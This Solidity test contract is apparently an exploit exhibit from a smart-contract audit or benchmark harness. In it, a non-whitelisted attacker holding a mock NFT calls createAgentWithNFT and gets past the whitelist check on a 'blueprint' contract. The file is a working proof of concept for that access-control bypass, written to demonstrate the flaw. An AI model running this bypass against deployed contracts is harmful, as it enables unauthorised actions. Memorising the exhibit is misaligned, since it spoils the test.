// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC4);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);

        // Admin configures the NFT contract used for ownership checks
        blueprint.setNFTContractAddress(address(nft));

        // Sanity: attacker is not whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = keccak256("bypass-project");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (pid, "base64Proposal", address(0), "https://server", 1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreateAgentWithNFT", address(blueprint), data);
        assertTrue(ok, "whitelist bypass failed");

        // Agent creation succeeded for a non-whitelisted user
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request created");
    }
}
